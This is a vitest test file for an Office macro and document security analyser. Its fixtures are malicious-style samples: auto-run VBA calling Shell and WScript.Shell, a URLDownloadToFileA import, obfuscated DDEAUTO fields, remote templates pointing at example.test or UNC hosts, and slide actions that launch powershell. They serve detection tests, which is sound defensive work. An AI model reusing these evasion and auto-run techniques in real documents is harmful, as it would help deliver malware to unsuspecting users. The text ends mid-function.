import { createCipheriv, createHash } from 'node:crypto';
import { ToolError } from '@tiffin/core';
import { unzipSync, zipSync } from 'fflate';
import { describe, expect, it } from 'vitest';
import { readCompound } from '../src/lib/cfb';
import { canClean, withoutMacros, withoutSheets } from '../src/security/macros/clean';
import { textsOf } from '../src/security/macros/code';
import { codeFile } from '../src/security/macros/export';
import { fieldsIn, relations } from '../src/security/macros/links';
import { meaningOf, type Meaning } from '../src/security/macros/meaning';
import { openOfficeFile, type Office } from '../src/security/macros/open';
import { paint } from '../src/security/macros/paint';
import { compound, projectStreams, sampleFile, writeWorkbook, type Written } from '../src/security/macros/sample';
import { newRoom, projectsIn, readProject } from '../src/security/macros/vba';
import { binarySheets, fromExcel, locked, oldSheets } from './macro-files';

const file = (name: string, data: Blob | Uint8Array) => ({ name, type: '', blob: data instanceof Blob ? data : new Blob([new Uint8Array(data)]) });
async function open(name: string, data: Blob | Uint8Array, password?: string): Promise<Office> {
	const office = await openOfficeFile(file(name, data), password);
	if ('asks' in office) throw new Error('It asks for a password');
	return office;
}
const workbook = async (...modules: Written[]) => writeWorkbook({ rows: [['x']], project: await compound(projectStreams(modules)) });
/** What's said about the code of one module, without making a file. */
const about = (code: string, { kind = 'module', program = 'excel', ...rest }: Partial<Office> & { kind?: Office['modules'][number]['kind'] } = {}): Meaning =>
	meaningOf({ program, newer: true, modules: [{ name: 'Module1', kind, code }], auto: [], links: [], differs: [], locked: false, searched: false, sealed: false, lockedWith: null, unread: [], cut: false, blob: new Blob(), ...rest });
const encode = (text: string) => new TextEncoder().encode(text);
const zip = (parts: Record<string, string | Uint8Array>) => zipSync(Object.fromEntries(Object.entries(parts).map(([name, data]) => [name, typeof data === 'string' ? encode(data) : data])));
const links = (...list: [type: string, target: string, mode?: string][]) => `<Relationships>${list.map(([type, target, mode], i) => `<Relationship Id="r${i}" Type="http://x/${type}" Target="${target}"${mode ? ` TargetMode="${mode}"` : ''}/>`).join('')}</Relationships>`;
/** A Word document with these parts. */
const document = (parts: Record<string, string | Uint8Array>, main = 'word/document.xml') => zip({
	'[Content_Types].xml': `<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/${main}" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`,
	'_rels/.rels': links(['officeDocument', `/${main}`]), [main]: '<w:document/>', ...parts
});
const signsOf = (office: Office) => meaningOf(office).signs.map(({ id }) => id);
const can = (code: string, rest?: Parameters<typeof about>[1]) => about(`Sub Test()\n${code}\nEnd Sub`, rest).can.map(({ id }) => id);

describe('reads macros', () => {
	it('of a VBA project that Excel packed', () => {
		const [project] = projectsIn(readCompound(fromExcel())).map((project) => readProject(project));
		expect(project!.modules.map(({ name, kind }) => [name, kind])).toEqual([['Module1', 'module'], ['ThisWorkbook', 'class'], ['Sheet1', 'class'], ['Sheet2', 'class'], ['Sheet3', 'class']]);
		expect(project!.modules[0]!.code).toMatch(/^Sub TestMacro\(\)\n[\s\S]+ {4}ActiveCell\.FormulaR1C1 = "This is a macro workbook"\n {4}Range\("A2"\)\.Select\nEnd Sub$/);
		expect(project).toMatchObject({ differs: [], locked: false, searched: false });
	});

	it('of Excel 4 in old and in binary workbooks', async () => {
		for (const [name, data] of [['old.xls', oldSheets()], ['new.xlsb', binarySheets()]] as const) {
			const office = await open(name, data);
			expect(office.modules, name).toEqual([{ name: 'Macro1', kind: 'sheet', hidden: 0, code: 'A1: =ALERT("This is a sample Excel 4 macro")\nA2: =HALT()' }]);
			expect(meaningOf(office).starts, name).toMatchObject([{ id: 'open', names: [{ name: 'Auto_Open (Macro1!$A$1)', place: { module: 0, line: 1 } }] }]);
		}
	});

	it('even if the project’s list of modules is gone', async () => {
		const { 'VBA/dir': _, ...streams } = projectStreams([{ name: 'Left', code: 'Sub AutoOpen()\nEnd Sub' }]);
		const office = await open('a.xlsm', writeWorkbook({ rows: [['x']], project: await compound(streams) }));
		expect(office.modules).toMatchObject([{ name: 'Left', code: 'Sub AutoOpen()\nEnd Sub' }]);
		expect(meaningOf(office).signs.map(({ id }) => id)).toEqual(['lost']);
	});

	it('with a compiled copy that says something else', async () => {
		const text = (own: string) => [0xb9, 0, own.length, 0, ...Buffer.from(own)];
		const differs = async (...texts: string[]) => meaningOf(await open('a.xlsm', await workbook({ name: 'Module1', code: 'Sub Hello()\nMsgBox "Good morning"\nEnd Sub', compiled: Uint8Array.from(texts.flatMap(text)) })));
		expect((await differs('Good morning', 'https://example.test/b')).copies).toEqual([{ module: 'Module1', texts: ['https://example.test/b'] }]);
		expect((await differs('First old text', 'Second old text', 'Good morning')).signs).toMatchObject([{ id: 'differs' }]);
		// VBA can keep one text from before a change.
		expect((await differs('Good evening', 'Good morning')).signs).toEqual([]);
	});
});

describe('puts texts together', () => {
	const texts = (code: string, formula = false) => textsOf([{ code, formula }])[0]!;

	it.each([
		['"pow" & "der"', 'powder'],
		['Chr(99) & ChrW$(&H61) & VBA.Chr(108) & Chr$(65 + 2) & ".exe"', 'calC.exe'],
		['StrReverse("exe.clac")', 'calc.exe'],
		['Replace("c#a#l#c.exe", "#", "")', 'calc.exe'],
		['Mid("xxcalc.exexx", 3, 8)', 'calc.exe'],
		['Join(Array("c", "a", "lc"), "")', 'calc'],
		['Chr(70 Xor 37) & "alc"', 'calc'],
		['"ca" + _\n  Left("lc.exe123", 6)', 'calc.exe']
	])('%s', (code, text) => {
		const made = texts(`x = ${code}`).find((own) => own.text === text);
		expect(made, JSON.stringify(texts(`x = ${code}`))).toBeTruthy();
		if (!code.includes('\n')) expect(made!.hidden).toBe(true);
	});

	it('across lines, constants and functions', () => {
		const code = 'Const A = "ca" & "lc"\nFunction Name2()\nName2 = A & ".exe"\nEnd Function\nSub B()\ns = ""\ns = s & "one "\ns = s & "two"\nx = Name2() & " " & Unknown & "!"\nEnd Sub';
		expect(texts(code).map(({ text, line }) => [text, line])).toEqual([['calc', 1], ['calc.exe', 3], ['one two', 8], ['calc.exe \ufffc!', 9]]);
	});

	it('from the cells of a macro sheet, also ones that a command fills', () => {
		const code = 'A1: =CHAR(104)&"ttp"\nA2: =FORMULA(A1&"://example.test/x",B1)\nA3: =OPEN($B$1)';
		expect(texts(code, true).filter(({ line }) => line === 3).map(({ text }) => text)).toEqual(['http://example.test/x']);
	});

	it('and not what ordinary code does', () => {
		for (const code of ['x = "He said " & Chr(34) & name & Chr(34) & Chr(13) & Chr(10)', 'x = Replace(y, ",", "")', 'x = Replace("1,5", ",", ".")', 'x = "version-v" & version', "' \"ca\" & \"lc\"", 'x = "A long text that goes" & _\n "on here"'])
			expect(texts(code).filter(({ hidden }) => hidden), code).toEqual([]);
	});

	it('in Base64, as numbers, and as PowerShell wants it', () => {
		const wide = Buffer.from('start calc.exe', 'utf16le').toString('base64');
		for (const text of [Buffer.from('https://example.test/a').toString('base64'), Buffer.from('https://example.test/a').toString('hex')]) expect(about(`x = "${text}"`).hosts).toMatchObject([{ host: 'example.test', hidden: true }]);
		expect(about(`x = "program -e ${wide}"`).hidden).toMatchObject([{ text: 'start calc.exe', line: 1 }]);
		// It has the right letters for it, and is a name.
		expect(about('x = "CustomerNameTextBox1"').hidden).toEqual([]);
	});
});

describe('says what macros can do', () => {
	it.each([
		['start', 'x = Shell("calc.exe", 1)'], ['start', 'If a Then Shell "calc.exe"'], ['start', 'CreateObject("WScr" & "ipt.Shell").Run "calc.exe"'], ['start', 'GetObject("winmgmts:").Get("Win32_" & "Process").Create "calc.exe"'],
		['fetch', 'CreateObject("MSXML2.ServerXMLHTTP.6.0").Open "GET", a'], ['fetch', 'Workbooks.Open "https://example.test/a.xlsx"'], ['fetch', 'With ActiveSheet.QueryTables.Add("URL;https://example.test", r)'],
		['files', 'Kill path'], ['files', '10 Kill path'], ['files', 'Open path For Output As #1'], ['files', 'Name a As b'], ['files', 'ThisWorkbook.SaveAs path'], ['registry', 'x = GetSetting("a", "b", "c")'],
		['code', 'Application.ExecuteExcel4Macro "a()"'], ['macros', 'ThisWorkbook.VBProject.VBComponents.Import a'], ['mail', 'Set o = CreateObject("Outlook.Application")'], ['who', 'x = Environ("USERNAME")'],
		['keys', 'SendKeys "{ENTER}"'], ['later', 'Application.OnTime Now + 1, "Test"'], ['hide', 'Sheets(1).Visible = xlSheetVeryHidden'], ['hide', 'Application.Visible = False']
	])('%s: %s', (id, code) => expect(can(code)).toContain(id));

	it('and names functions of Windows', () => {
		const code = 'Private Declare PtrSafe Function Get Lib "url" & "mon" Alias "URLDownloadToFileA" (ByVal a As Long) As Long';
		expect(about(code).can.map(({ id, places }) => [id, places[0]!.line])).toEqual([['fetch', 1], ['system', 1]]);
	});

	it.each(['form.Run', 'Dim shell As Object', 'shell = 1', 'Name = "x"', "' Shell \"calc.exe\"", 'Rem Kill path', 'x = "Shell, Kill and Open"', 'Sheets("Output").Select', 'Workbooks.Open path', 'x = openFile', 'Call Test(shell)', "' a note that goes on _\n Kill path"])('nothing for %s', (code) => expect(can(code)).toEqual([]));

	it('on a macro sheet', () => {
		const { can: list, signs } = about('', { modules: [{ name: 'M', kind: 'sheet', hidden: 2, code: 'A1: =EXEC("calc.exe")\nA2: =FORMULA("=HALT()",A3)\nA3: text with EXEC(1)' }], auto: [{ when: 'open', name: 'Auto_Open', place: 'M!$A$1' }] });
		expect(list.map(({ id, places }) => [id, places.map(({ line }) => line)])).toEqual([['start', [1]], ['code', [2]]]);
		expect(signs.map(({ id }) => id)).toEqual(['acts', 'sheet']);
	});
});

describe('says when they run', () => {
	const starts = (code: string, rest?: Parameters<typeof about>[1]) => about(code, rest).starts.map(({ id, names }) => [id, names.map(({ name }) => name).join()]);

	it('by the names that Office looks for, in the module where it does', () => {
		const code = 'Private Sub Workbook_Open()\nEnd Sub\nSub Worksheet_Change(ByVal Target As Range)\nEnd Sub\nSub Box1_MouseMove()\nEnd Sub\nSub Button1_Click()\nEnd Sub';
		expect(starts(code, { kind: 'class' })).toEqual([['open', 'Workbook_Open'], ['change', 'Worksheet_Change'], ['control', 'Box1_MouseMove']]);
		expect(starts(code)).toEqual([]);
		expect(starts('Sub AUTO_OPEN()\nEnd Sub\nFunction AutoClose()\nEnd Function')).toEqual([['open', 'AUTO_OPEN'], ['close', 'AutoClose']]);
		expect(starts("' Sub Auto_Open()\nCall Auto_Open\nx = \"Sub Auto_Open()\"")).toEqual([]);
		const command = 'Sub FileSave()\nEnd Sub\nSub ToolsMacro()\nEnd Sub';
		expect(starts(command)).toEqual([]);
		expect(about(command, { program: 'word' })).toMatchObject({ starts: [{ id: 'command' }], signs: [{ id: 'editor' }] });
	});

	it('and follows the calls from there', () => {
		const rest = 'Sub First()\nApplication.OnTime Now, "Second"\nEnd Sub\nSub Second()\nShell "calc.exe"\nEnd Sub\nSub Alone()\nKill path\nEnd Sub';
		const { starts: list, signs } = about(`Sub Auto_Open()\nFirst\nEnd Sub\n${rest}`);
		expect(list[0]!.can).toEqual(['Start other programs', 'Start again later by itself']);
		expect(signs.map(({ id }) => id)).toEqual(['acts']);
		expect(about(`Sub Auto_Open()\nMsgBox "Hello"\nEnd Sub\n${rest}`)).toMatchObject({ starts: [{ can: [] }], signs: [] });
	});
});

describe('finds what a document does without macros', () => {
	const run = (text: string) => `<w:r><w:instrText xml:space="preserve">${text}</w:instrText></w:r>`;
	const mark = (type: string) => `<w:r><w:fldChar w:fldCharType="${type}"/></w:r>`;

	it('such as a template from another computer, which a copy leaves out', async () => {
		const office = await open('a.docx', document({
			'word/_rels/settings.xml.rels': '<Relationships><Relationship Id="rId1" Type="http://x/attachedTemplate" Target="https://example.test/a.dotm" TargetMode="External"/></Relationships>',
			'word/settings.xml': '<w:settings><w:zoom w:percent="100"/><w:attachedTemplate r:id="rId1"/></w:settings>', 'word/_rels/document.xml.rels': '<Relationships><Relationship Id="s" Type="http://x/settings" Target="settings.xml"/></Relationships>'
		}));
		expect(office.links).toEqual([{ id: 'template', text: 'https://example.test/a.dotm' }]);
		expect(meaningOf(office).signs.map(({ id }) => id)).toEqual(['template']);
		const { blob, name } = await withoutMacros(office, 'a.docx');
		const parts = unzipSync(new Uint8Array(await blob.arrayBuffer()));
		expect(name).toBe('a-without-macros.docx');
		expect(new TextDecoder().decode(parts['word/settings.xml'])).toBe('<w:settings><w:zoom w:percent="100"/></w:settings>');
		expect(new TextDecoder().decode(parts['word/_rels/settings.xml.rels'])).toBe('<Relationships></Relationships>');
	});

	it('or a field that asks another program, also in pieces and letter by letter', async () => {
		const letters = `${mark('begin')}${run(' QUOTE 68 68 69 ')}${mark('separate')}DDE${mark('end')}`;
		const office = await open('a.docx', document({ 'word/document.xml': `<w:document>${mark('begin')}${letters}${run('AUTO c:\\\\x.exe ')}${run('&quot;a&quot;')}${mark('end')}<w:fldSimple w:instr=' INCLUDEPICTURE "https://example.test/a.png" '/></w:document>` }));
		expect(office.links).toEqual([{ id: 'dde', text: 'DDEAUTO c:\\\\x.exe "a"' }, { id: 'picture', text: 'https://example.test/a.png' }]);
	});

	it('but not a link that people click, or the template on their own computer', async () => {
		const link = (type: string, target: string) => `<Relationship Id="${type}" Type="http://x/${type}" Target="${target}" TargetMode="External"/>`;
		const office = await open('a.docx', document({ 'word/_rels/document.xml.rels': `<Relationships>${link('hyperlink', 'https://example.test')}${link('attachedTemplate', 'C:\\Templates\\Normal.dotm')}</Relationships>` }));
		expect(office.links).toEqual([]);
		expect(canClean(office)).toBe(false);
	});
});

describe('files that are built to mislead', () => {
	const code = 'Sub AutoOpen()\nShell "calc.exe"\nEnd Sub';
	const project = (...modules: Written[]) => compound(projectStreams(modules.length ? modules : [{ name: 'A', code }]));
	const field = (text: string) => `<w:document><w:r><w:instrText>${text}</w:instrText></w:r></w:document>`.replace('<w:r>', '<w:r><w:fldChar w:fldCharType="begin"/>').replace('</w:r></w:document>', '<w:fldChar w:fldCharType="end"/></w:r></w:document>');
	const dde = 'DDEAUTO c:\\\\x.exe';
	const u16 = (...values: number[]) => new Uint8Array(new Uint16Array(values).buffer);
	const u32 = (...values: number[]) => new Uint8Array(new Uint32Array(values).buffer);
	const join = (...parts: (Uint8Array | number[] | string)[]) => new Uint8Array(parts.flatMap((part) => [...(typeof part === 'string' ? Buffer.from(part, 'latin1') : part)]));
	const wide = (text: string) => new Uint8Array(Buffer.from(text, 'utf16le'));
	/** A file that somebody dropped into a document. */
	const dropped = (name: string) => compound({ '\x01Ole10Native': join(u32(0), u16(2), `${name}\0C:\\${name}\0`, u32(3, 1), '\0', u32(4), 'MZ..') });
	/** The parts of a workbook, to change some of them. */
	const book = async (...args: Parameters<typeof writeWorkbook>) => unzipSync(new Uint8Array(await writeWorkbook(...args).arrayBuffer()));
	const text = (bytes: Uint8Array | undefined) => new TextDecoder().decode(bytes);

	it('by the names of their parts', async () => {
		const main = { 'word/_rels/document.xml.rels': links(['vbaProject', 'vbaProject.png']) };
		const office = await open('a.docm', document({ ...main, 'word/vbaProject.png': await project() }));
		expect(office.modules.map((module) => module.code)).toEqual([code]);
		expect(signsOf(office)).toEqual(['acts']);
		for (const name of ['word/my.document.xml', 'word/settings2.xml', 'Word/Document.xml'])
			expect(signsOf(await open('a.docx', document({ [name]: field(dde) }, name))), name).toEqual(['dde']);
		expect((await open('a.docx', document({ 'word/objects/one.bin': await dropped('invoice.exe') }))).links).toEqual([{ id: 'file', text: 'invoice.exe', runs: true }]);
		const ribbon = document({ 'ribbon/own.xml': '<customUI onLoad="A.First"><tab getLabel="Second" id="x"/></customUI>', 'word/vbaProject.bin': await project({ name: 'A', code: 'Sub First()\nEnd Sub\nSub Second()\nShell "calc.exe"\nEnd Sub' }) });
		const meaning = meaningOf(await open('a.docm', ribbon));
		expect([meaning.starts.map(({ id, names }) => [id, names.map(({ name }) => name).join()]), meaning.signs.map(({ id }) => id)]).toEqual([[['open', 'A.First,Second']], ['acts']]);
	});

	it('by what they say about themselves', async () => {
		// Two parts with the same name, and two that only differ in capital letters.
		const twins = (name: string) => Uint8Array.from(Buffer.from(document({ 'word/vbaProject.bin': new Uint8Array(3), [name]: '' })).toString('latin1').replaceAll(name, 'word/vbaProject.bin'), (c) => c.charCodeAt(0));
		expect(signsOf(await open('a.docx', twins('word/vbaProject.b_n')))).toContain('unseen');
		expect(signsOf(await open('a.docx', document({ 'word/a.xml': '<a/>', 'word/A.xml': '<a/>' })))).toEqual(['unseen']);
		const shown = await book({ rows: [['x']], project: await project({ name: 'A', code: 'Sub Hello()\nEnd Sub' }) });
		const both = Buffer.from(zip({ ...shown, 'xl/vbaProject.b_n': await project() })).toString('latin1').replaceAll('.b_n', '.bin');
		expect((await open('a.xlsm', Uint8Array.from(both, (c) => c.charCodeAt(0)))).modules.map((module) => module.code)).toEqual(['Sub Hello()\nEnd Sub', code]);
		// A part that says it's larger than what's read, and one that isn't what it seems.
		const large = Buffer.from(document({ 'word/vbaProject.bin': await project() }));
		large.writeUInt32LE(100_000_000, large.lastIndexOf('word/vbaProject.bin') - 22);
		const office = await open('a.docm', large);
		expect([office.modules, office.unread, signsOf(office)]).toEqual([[], ['word/vbaProject.bin'], ['unseen']]);
		for (const data of [new Uint8Array(600).fill(0xd0, 0, 1).fill(0xcf, 1, 2).fill(0x11, 2, 3).fill(0xe0, 3, 4), encode('{\\rtf1 x}'), encode('PK\x03\x04 x')]) expect(signsOf(await open('a.docx', document({ 'word/a.dat': data })))).toEqual(['unseen']);
	});

	it.each<[string, Record<string, string>, string]>([
		['another prefix', { 'word/_rels/settings.xml.rels': '<ж:Relationships><ж:Relationship Id="a" Type="http://x/attachedTemplate" Target="https://example.test/a.dotm" TargetMode="External"/></ж:Relationships>' }, 'template'],
		['letters as numbers', { 'word/_rels/settings.xml.rels': links(['attachedTemplate', '&#x00000068;ttps://example.test/a.dotm', 'External']) }, 'template'],
		['a sign that ends a tag elsewhere', { 'word/_rels/settings.xml.rels': '<Relationships><Relationship Id="a>" Type="http://x/attachedTemplate" Target="https://example.test/a.dotm" TargetMode="External"/></Relationships>' }, 'template'],
		['another attribute of the same name', { 'word/_rels/settings.xml.rels': '<Relationships><Relationship Id="a" Type="http://x/attachedTemplate" Target="https://example.test/a.dotm" x:Target="C:\\a.dotm" TargetMode="External"/></Relationships>' }, 'template'],
		['a section for plain text', { 'word/document.xml': field(`<![CDATA[${dde}]]>`) }, 'dde'],
		['a comment in the middle', { 'word/document.xml': field(dde.replace('AUTO', '<!-- x -->AUTO')) }, 'dde'],
		['ten thousand spaces', { 'word/document.xml': field(' '.repeat(10_000) + dde) }, 'dde'],
		['a name that another field keeps', { 'word/document.xml': field('SET x "DDE"').replace('</w:document>', field('').slice(12).replace('<w:instrText>', '<w:fldChar w:fldCharType="begin"/><w:instrText>REF x</w:instrText><w:fldChar w:fldCharType="end"/><w:instrText>AUTO c:\\\\x.exe')) }, 'dde']
	])('with %s', async (_, parts, sign) => expect(signsOf(await open('a.docx', document(parts)))).toEqual([sign]));

	it('with a server written in another way', async () => {
		const template = async (target: string) => signsOf(await open('a.docx', document({ 'word/_rels/settings.xml.rels': links(['attachedTemplate', target, 'External']) })));
		for (const away of ['file:////192.0.2.1/s/a.dotm', '//192.0.2.1/s/a.dotm', '\\\\192.0.2.1\\s\\a.dotm', 'file://192.0.2.1/a.dotm', 'file:///\\\\192.0.2.1\\a', '\\\\?\\UNC\\192.0.2.1\\a', 'mhtml:http://x!y']) expect(await template(away), away).toEqual(['template']);
		for (const own of ['file:///C:/a/Normal.dotm', 'C:\\a\\Normal.dotm', '\\\\?\\C:\\a.dotm', '/a.dotm', 'Normal.dotm', 'file:///C|/a.dotm']) expect(await template(own), own).toEqual([]);
	});

	it('with macro sheets in unusual XML', async () => {
		const parts = await book({ rows: [['x']], macros: ['EXEC("calc.exe")', 'HALT()'], auto: 'Auto_Open' });
		const sheet = text(parts['xl/macrosheets/sheet1.xml']);
		const variants: [string, Record<string, string | Uint8Array>][] = [
			['cells without an address', { ...parts, 'xl/macrosheets/sheet1.xml': sheet.replaceAll(/ r="A?\d"/g, '') }],
			['a section for plain text', { ...parts, 'xl/macrosheets/sheet1.xml': sheet.replace(/(<f>)([^<]*)(<\/f>)/, (_all, start: string, own: string, end: string) => `${start}<![CDATA[${own.replaceAll('&quot;', '"')}]]>${end}`) }],
			['a long prefix', { ...parts, 'xl/workbook.xml': text(parts['xl/workbook.xml']).replace(/<(\/?)(definedNames?)/g, '<$1a-b:$2') }],
			['capital letters', { ...Object.fromEntries(Object.entries(parts).filter(([name]) => name !== 'xl/_rels/workbook.xml.rels')), 'xl/_rels/Workbook.xml.rels': parts['xl/_rels/workbook.xml.rels']! }]
		];
		for (const [what, changed] of variants) {
			const office = await open('a.xlsm', zip(changed));
			expect(office.modules, what).toEqual([{ name: 'Data', kind: 'sheet', hidden: 2, code: 'A1: =EXEC("calc.exe")\nA2: =HALT()' }]);
			expect(signsOf(office), what).toEqual(['acts', 'sheet']);
		}
		// More cells than are read.
		const many = await open('a.xlsm', zip({ ...parts, 'xl/macrosheets/sheet1.xml': sheet.replace('<sheetData>', `<sheetData>${'<c><v>1</v></c>'.repeat(50_001)}`) }));
		expect([many.unread, signsOf(many)]).toEqual([['Data'], ['sheet', 'unseen']]);
	});

	it('in old Word files, where the text can lie in any order', async () => {
		const main = new Uint8Array(0x1000);
		const set = (at: number, ...data: Uint8Array[]) => main.set(join(...data), at);
		const pieces = ['.exe \x15', 'DDEAUTO c:', '\x13', '\\\\x'];
		const places = [0x801, 0x901, 0xa01, 0xb01];
		pieces.forEach((piece, i) => set(places[i]!, wide(piece)));
		const order = [2, 1, 3, 0];
		const ends = order.reduce((all, i) => [...all, all.at(-1)! + pieces[i]!.length], [0]);
		const list = join(u32(...ends), ...order.map((i) => join(u16(0), u32(places[i]!), u16(0))));
		const names = (template: string) => join(u16(0xffff, 2, 0, 0, template.length), wide(template));
		const write = async (template: string) => {
			const table = join([0], names(template), [2], u32(list.length), list);
			const size = names(template).length;
			set(0, u16(0xa5ec), new Uint8Array(8), [0, 2] as unknown as Uint8Array);
			set(0x19a, u32(1, size, 1 + size, 5 + list.length));
			return open('a.doc', await compound({ WordDocument: main, '1Table': table }));
		};
		// It starts at an odd place, and has another ending.
		const office = await write('https://example.test/a?b');
		expect(office.links).toEqual([{ id: 'dde', text: 'DDEAUTO c:\\\\x.exe' }, { id: 'template', text: 'https://example.test/a?b' }]);
		expect(signsOf(office)).toEqual(['template', 'dde']);
		expect(signsOf(await write('C:\\Templates\\Letter.dot'))).toEqual(['dde']);
	});

	it('with a program behind a click in a presentation', async () => {
		const slide = (name: string) => zip({
			'[Content_Types].xml': '<Types/>', '_rels/.rels': links(['officeDocument', 'ppt/presentation.xml']), 'ppt/presentation.xml': '<p:presentation/>',
			'ppt/slides/slide1.xml': `<p:sld><a:${name} r:id="r0" action="pp&#97;ction://program"/><a:hlinkHover action="ppaction://macro?name=Peek"/><a:hlinkClick action="ppaction://macro?name=Asked"/></p:sld>`,
			'ppt/slides/_rels/slide1.xml.rels': links(['hyperlink', 'powershell%20-x', 'External'])
		});
		for (const name of ['hlinkClick', 'hlinkMouseOver']) {
			const office = await open('a.pptx', slide(name));
			expect([office.links, signsOf(office)]).toEqual([[{ id: 'program', text: 'powershell -x', runs: true }], ['program']]);
			expect(meaningOf(office).starts.map(({ id, names }) => [id, names.map((own) => own.name)])).toEqual([['control', ['Peek']]]);
		}
		// The same in an old one: a group with the kind of action and its name.
		const record = (head: number, type: number, data: Uint8Array) => join(u16(head, type), u32(data.length), data);
		const action = (kind: number, over: number, name: string) => record((over << 4) | 15, 0x0ff2, join(record(0, 0x0ff3, join(u32(0, 0), [kind], new Uint8Array(7))), record(0x20, 0x0fba, wide(name))));
		const old = await open('a.ppt', await compound({ 'PowerPoint Document': record(15, 1000, join(action(2, 0, 'calc.exe'), action(1, 1, 'Peek'), action(1, 0, 'Asked'))) }));
		expect([old.links, old.auto.map(({ name }) => name)]).toEqual([[{ id: 'program', text: 'calc.exe', runs: true }], ['Peek']]);
	});

	it('with a macro that’s called Main, in Word', () => {
		const main = { name: 'AutoOpen', kind: 'module' as const, code: 'Sub MAIN()\nShell "calc.exe"\nEnd Sub' };
		expect(about('', { program: 'word', modules: [main] })).toMatchObject({ starts: [{ id: 'open', names: [{ name: 'AutoOpen.MAIN' }] }], signs: [{ id: 'acts' }] });
		expect(about('', { program: 'excel', modules: [main] }).starts).toEqual([]);
		expect(about('', { program: 'word', modules: [{ ...main, name: 'Tools' }] }).starts).toEqual([]);
	});

	it('with so much that the rest is never reached', () => {
		const long = `Const A = "${'x'.repeat(1000)}"\n${`x = A${' & A'.repeat(90)}\n`.repeat(300)}`;
		const harmful = `Sub AutoOpen()\nCreateObject("WScr" & "ipt.Shell").Run "power" & "shell x"\nEnd Sub`;
		const modules = [long, harmful].map((own, i) => ({ name: `M${i}`, kind: 'module' as const, code: own }));
		expect(about('', { program: 'word', modules }).signs.map(({ id }) => id)).toContain('unseen');
		expect(about(`x = ${'('.repeat(200)}"a"${')'.repeat(200)}`).signs.map(({ id }) => id)).toEqual(['unseen']);
		// More names than are shown, and the last one does it.
		const names = Array.from({ length: 400 }, (_, i) => ({ name: `M${i}`, kind: 'module' as const, code: `Sub Auto_Open()\n${i === 399 ? 'Shell "calc.exe"' : ''}\nEnd Sub` }));
		expect(about('', { modules: names }).signs.map(({ id }) => id)).toEqual(['acts']);
	});

	it('with locked contents, which aren’t called harmless', async () => {
		const office = await open('a.xls', await compound({ Workbook: join(u16(0x809, 4, 0x600, 5), u16(0x2f, 2, 0)) }));
		expect([office.sealed, office.modules, signsOf(office)]).toEqual([true, [], ['unseen']]);
	});

	it('with more code than fits, or none beside a compiled copy', async () => {
		// Six bytes that stand for 4096 letters.
		const chunk = [0x03, 0xb0, 2, 65, 0xff, 0x0f];
		const streams = projectStreams(Array.from({ length: 5 }, (_, i) => ({ name: `M${i}`, code: '' })));
		for (let i = 0; i < 5; i++) streams[`VBA/M${i}`] = Uint8Array.from([1, ...Array<number[]>(2040).fill(chunk).flat()]);
		const room = newRoom();
		const [found] = projectsIn(readCompound(await compound(streams))).map((own) => readProject(own, room));
		expect(room.cut).toBe(true);
		expect(found!.modules.reduce((n, module) => n + module.code.length, 0)).toBeLessThanOrEqual(32 * 1024 * 1024);
		const lines = (...sizes: number[]) => join([0xfe, 0xca, 1, 0], u16(sizes.length), ...sizes.map((size) => join(u32(0), u16(size, 0), u32(0))), new Uint8Array(10));
		const removed = async (own: string, ...sizes: number[]) => signsOf(await open('a.xlsm', await workbook({ name: 'ThisWorkbook', class: true, code: own, compiled: lines(...sizes) })));
		expect(await removed('', 20, 8, 4)).toEqual(['differs']);
		expect(await removed('Sub A()\nEnd Sub', 20, 8, 4)).toEqual(['differs']);
		expect(await removed('', 0, 0)).toEqual([]);
		expect(await removed('Sub A()\n\nEnd Sub', 20, 0, 4)).toEqual([]);
	});

	it('with data from the internet, or a document in the document', async () => {
		const connection = (own: string) => `<connections><connection id="1" ${own}><webPr url="https://example.test/x"/></connection></connections>`;
		const parts = await book({ rows: [['x']] });
		expect((await open('a.xlsx', zip({ ...parts, 'xl/connections.xml': connection('refreshOnLoad="1"') }))).links).toEqual([{ id: 'object', text: 'https://example.test/x' }]);
		expect(signsOf(await open('a.xlsx', zip({ ...parts, 'xl/connections.xml': connection('') })))).toEqual([]);
		const binary = { 'xl/_rels/workbook.xml.rels': links(['connections', 'connections.bin']), 'xl/connections.bin': join([1, 2, 3], wide('https://example.test/y'), [0, 0]) };
		expect((await open('a.xlsx', zip({ ...parts, ...binary }))).links).toEqual([{ id: 'book', text: 'https://example.test/y' }]);
		// Its name says that it has no macros.
		const inner = zip(await book({ rows: [['x']], project: await project() }));
		const office = await open('a.docx', document({ 'word/embeddings/list.xlsx': inner }));
		expect([office.links, office.modules.map(({ inside }) => inside), signsOf(office)]).toEqual([[{ id: 'file', text: 'list.xlsx', runs: true }], ['list.xlsx'], ['acts', 'file']]);
		expect(signsOf(await open('a.docx', document({ 'word/embeddings/list.xlsx': zip(parts) })))).toEqual([]);
		// Word takes such a part into its own text.
		const chunk = await open('a.docx', document({ 'word/own.bin': document({ 'word/document.xml': field(dde) }), 'word/_rels/document.xml.rels': links(['aFChunk', 'own.bin']) }));
		expect(signsOf(chunk)).toEqual(['dde', 'file']);
	});

	it('but not with sizes that other programs write for large files', async () => {
		const data = document({ 'word/vbaProject.bin': await project() });
		const view = new DataView(data.buffer, data.byteOffset);
		const end = data.length - 22;
		const list: Uint8Array[] = [];
		for (let at = view.getUint32(end + 16, true); at < end; ) {
			const [packed, size, name] = [view.getUint32(at + 20, true), view.getUint32(at + 24, true), view.getUint16(at + 28, true)];
			const entry = data.slice(at, at + 46 + name);
			new DataView(entry.buffer).setUint32(20, 0xffffffff, true);
			new DataView(entry.buffer).setUint32(24, 0xffffffff, true);
			new DataView(entry.buffer).setUint16(30, 20, true);
			list.push(entry, join(u16(1, 16), u32(size, 0, packed, 0)));
			at += 46 + name;
		}
		const office = await open('a.docm', join(data.subarray(0, view.getUint32(end + 16, true)), ...list, data.subarray(end)));
		expect([office.modules.length, office.unread, signsOf(office)]).toEqual([1, [], ['acts']]);
	});
});

describe('opens locked files', () => {
	/** Encrypted as Office 2007 does it, by Node's own code. */
	async function lock(data: Uint8Array, password: string): Promise<Uint8Array> {
		const sha = (...parts: Uint8Array[]) => new Uint8Array(createHash('sha1').update(Buffer.concat(parts)).digest());
		const u32 = (...values: number[]) => new Uint8Array(new Uint32Array(values).buffer);
		const salt = Uint8Array.from({ length: 16 }, (_, i) => i);
		let key = sha(salt, Buffer.from(password, 'utf16le'));
		for (let i = 0; i < 50_000; i++) key = sha(u32(i), key);
